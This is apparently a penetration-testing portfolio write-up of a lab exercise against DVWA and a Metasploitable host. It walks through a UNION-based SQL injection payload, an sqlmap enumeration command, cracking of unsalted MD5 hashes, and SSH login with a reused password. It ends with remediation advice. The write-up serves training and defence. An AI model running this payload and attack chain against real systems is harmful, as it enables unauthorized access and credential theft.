---
title: "SQL Injection to Systems Compromise"
date: 2025-08-22
description: "A single SQL injection escalated to full Linux host compromise through weak MD5 password storage and credential reuse."
summary: "Exploited a SQL injection flaw in DVWA, extracted and cracked MD5 password hashes, and reused the recovered credentials to gain SSH access to the underlying host."
tags: ["SQL Injection", "SQLMap", "Password Cracking", "Credential Reuse", "SSH", "DVWA", "Kali Linux"]
categories: ["Penetration Testing"]
featureimage: "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcQwepXrEjtcMl23PIKwTjFOHQNlk8B7LpXHyQL4oo12Fw&s=10"
showTableOfContents: true
showReadingTime: true
showDate: true
draft: false
---

**Repository:** [SQL-Injection-System-Breach-Simulation](https://github.com/FranklineO-sec/SQL-Injection-System-Breach-Simulation)

## Executive Summary

This assessment demonstrates how a single SQL injection vulnerability can evolve into full host compromise when combined with weak password storage and credential reuse across the application and operating system layers.

Starting from a vulnerable web application parameter, I enumerated database credentials, cracked the extracted password hashes offline, and used the recovered credentials to gain unauthorized SSH access to the underlying Linux host. The engagement ended with retrieval of a proof-of-access artifact to validate the compromise.

| Attribute | Details |
|-----------|---------|
| **Category** | SQL Injection / Credential Compromise |
| **Risk Rating** | Critical |
| **Attack Vector** | SQL Injection → Credential Theft → SSH Access |
| **Target Environment** | DVWA on Linux |
| **Role** | Penetration Tester |
| **Tools Used** | SQLMap, CrackStation, OpenSSH, Kali Linux |

---

## Core Competencies

- **Automated Data Extraction:** Using automated exploitation tooling for database schema mapping, table mapping, and credential extraction.
- **Password Cracking:** Analyzing hash algorithms and using dictionary-based lookups to recover plaintext passwords.
- **Credential Reuse & Lateral Movement:** Turning a web-tier compromise into interactive operating system access.

---

## Technical Methodology

### Phase 1: Attack Surface Discovery & SQL Injection Validation

Initial testing focused on finding web application parameters vulnerable to SQL injection. Manual payload testing confirmed that user input was concatenated directly into backend SQL queries.

**Validation payload**

```sql
1' OR 1=1 UNION SELECT user, password FROM users #
```

**Application response**

```text
Surname: Me

ID: 1' OR 1=1 UNION SELECT user, password FROM users #

First name: Pablo
Surname: Picasso

First name: Bob
Surname: Smith

First name: admin
Surname: 5f4dcc3b5aa765d61d8327deb882cf99

First name: gordonb
Surname: e99a18c428cb38d5f260853678922e03

First name: 1337
Surname: 8d3533d75ae2c3966d7e0d4fcc69216b

First name: pablo
Surname: 0d107d09f5bbe40cade3de5c71e9e9b7

First name: smithy
Surname: 5f4dcc3b5aa765d61d8327deb882cf99
```

#### Assessment Analysis

The application returned user account records and their password hashes, confirming direct database manipulation through unsanitized input.

**Key observations**

- SQL injection successfully validated
- User records disclosed
- Password hashes exposed
- Database contents accessible without authorization

---

### Phase 2: Automated Database Enumeration & Credential Extraction

After the manual validation, I used SQLMap to automate database fingerprinting, schema enumeration, and credential extraction.

**Command**

```bash
sqlmap -u "http://<target_ip>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" --dbs --tables -D dvwa
```

#### Assessment Analysis

SQLMap identified the backend database structure and extracted credential-related data from the target database.

**Impact**

- Database discovery
- Table enumeration
- User credential extraction
- Hash acquisition for offline analysis

---

### Phase 3: Offline Password Cracking & Credential Recovery

Analysis of the extracted data showed unsalted MD5 password hashes. MD5 is cryptographically obsolete for password storage, so I checked the recovered hashes against known password databases.

**Extracted hash**

```text
5f4dcc3b5aa765d61d8327deb882cf99
```

**CrackStation result**

```text
Hash:   5f4dcc3b5aa765d61d8327deb882cf99
Type:   MD5
Result: password
```

#### Assessment Analysis

The password was recovered instantly, with no brute-force computation required.

**Key findings**

- Unsalted MD5 detected
- Password recovered immediately
- Evidence of weak password storage practices

---

### Phase 4: Cross-Tier Credential Reuse & SSH Access

To test whether the recovered credentials worked beyond the application layer, I attempted to authenticate to the underlying Linux server.

**Command**

```bash
ssh smithy@192.168.0.10
```

**Authentication result**

```text
$ ssh smithy@192.168.0.10

The authenticity of host '192.168.0.10 (192.168.0.10)' can't be established.
DSA key fingerprint is SHA256:kgTW5p1Amzh5MfHn9jIpZf2/pCIZq2TNrG9sh+fy95Q.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.0.10' (DSA) to the list of known hosts.
smithy@192.168.0.10's password:

Linux 32554753bfe5 4.13.0-21-generic

smithy@metasploitable:~$
```

#### Assessment Analysis

The SSH service accepted the recovered credentials, confirming password reuse between the application and operating system layers.

**Impact**

- Successful remote authentication
- Interactive shell obtained
- Host-level access established
- Attack expanded beyond the web application boundary

---

### Phase 5: Post-Exploitation Validation

After gaining shell access, I ran local enumeration to find a proof-of-compromise artifact.

**Commands**

```bash
ls
pwd
cat my_passwords.txt
```

**Output**

```text
smithy@metasploitable:~$ ls
my_passwords.txt

smithy@metasploitable:~$ pwd
/home/smithy

smithy@metasploitable:~$ cat my_passwords.txt
Congratulations!
You found the flag for Challenge 1!
The code for this challenge is:
8748****
```

> **Note:** The challenge code is partially redacted.

#### Assessment Analysis

Retrieving the artifact validated compromise of the host under the affected user's context, and completed the attack chain from web application exploitation to operating system access.

---

## Key Findings

| Finding | Risk |
|---------|------|
| SQL Injection Vulnerability | Critical |
| Database Credential Exposure | High |
| Unsalted MD5 Password Storage | High |
| Credential Reuse Across Systems | Critical |
| Unauthorized SSH Access | Critical |

---

## Attack Chain Summary

```text
SQL Injection
      │
      ▼
Database Enumeration
      │
      ▼
Credential Extraction
      │
      ▼
Hash Recovery
      │
      ▼
Password Disclosure
      │
      ▼
SSH Authentication
      │
      ▼
Host Compromise
```

---

## Business Impact

Successful exploitation could allow an attacker to:

- Access sensitive databases
- Harvest user credentials
- Gain operating system access
- Establish persistence
- Conduct lateral movement
- Exfiltrate sensitive information

The chain shows how a single application flaw can escalate into infrastructure-level compromise.

---

## Remediation Recommendations

### 1. Implement Parameterized Queries

Never concatenate user input directly into SQL statements.

**Secure PHP PDO example**

```php
$stmt = $pdo->prepare(
    'SELECT first_name, last_name
     FROM users
     WHERE user_id = :id'
);

$stmt->execute(['id' => $id]);

$user = $stmt->fetch();
```

### 2. Replace MD5 Password Storage

Retire MD5-based password storage immediately. Recommended alternatives:

- Argon2id
- bcrypt

Benefits:

- Salted password storage
- Resistance to rainbow-table attacks
- Increased computational cost for attackers

### 3. Eliminate Credential Reuse

Application credentials should never match operating system credentials. Recommended controls:

- Unique credentials per service
- Password vaulting
- Credential rotation policies
- Strong password standards

### 4. Harden SSH Authentication

- SSH key-based authentication
- Restrictions on password login
- Bastion hosts
- VPN-only administrative access
- Account lockout controls

### 5. Integrate Secure Development Practices

- Secure code reviews
- Static Application Security Testing (SAST)
- Dynamic Application Security Testing (DAST)
- Secure SDLC processes

---

## Conclusion

This assessment demonstrated a complete compromise path starting from a SQL injection vulnerability. Through database enumeration, credential extraction, password recovery, and credential reuse, I gained unauthorized access to the underlying Linux host.

The findings highlight the importance of secure query handling, modern password hashing standards, strong authentication controls, and strict credential separation between application and infrastructure layers.
